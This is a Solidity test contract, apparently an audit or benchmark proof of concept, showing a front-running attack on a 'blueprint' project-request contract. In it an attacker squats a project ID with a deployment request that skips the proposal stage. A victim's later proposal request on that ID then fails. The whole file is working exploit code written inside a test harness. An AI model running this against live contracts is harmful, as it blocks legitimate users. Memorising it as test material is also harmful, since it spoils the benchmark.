// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L00b1b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xBAD);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 pidA = bytes32(uint256(0xA1));
        bytes32 pidB = bytes32(uint256(0xB2));

        // probe before: victim's legitimate proposal request on a fresh projectId succeeds
        bytes memory dataA = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            pidA, "proposal", "https://app.crestal.network"
        );
        vm.prank(victim);
        bool okBefore = _probe("proposalRequest", address(blueprint), dataA);
        assertTrue(okBefore, "legit proposal request failed before attack");

        // attack: attacker squats pidB with a deployment request, no proposal stage
        vm.prank(attacker);
        (bool okAttack, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                pidB, "proposal", "https://app.crestal.network"
            )
        );
        assertTrue(okAttack, "attacker deployment request rejected");

        // prove claimed harm: deployment request exists while proposal request is zero
        (address solver, bytes32 proposalId, bytes32[] memory depIds) = blueprint.getProjectInfo(pidB);
        assertEq(proposalId, bytes32(0), "proposal request unexpectedly set");
        assertGt(depIds.length, 0, "no deployment request recorded");
        assertEq(solver, address(0), "solver unexpectedly set");

        // probe after: victim's fresh proposal request on pidB now reverts
        bytes memory dataB = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            pidB, "proposal", "https://app.crestal.network"
        );
        vm.prank(victim);
        bool okAfter = _probe("proposalRequest", address(blueprint), dataB);
        assertFalse(okAfter, "victim proposal request still succeeded after attacker squat");
    }
}
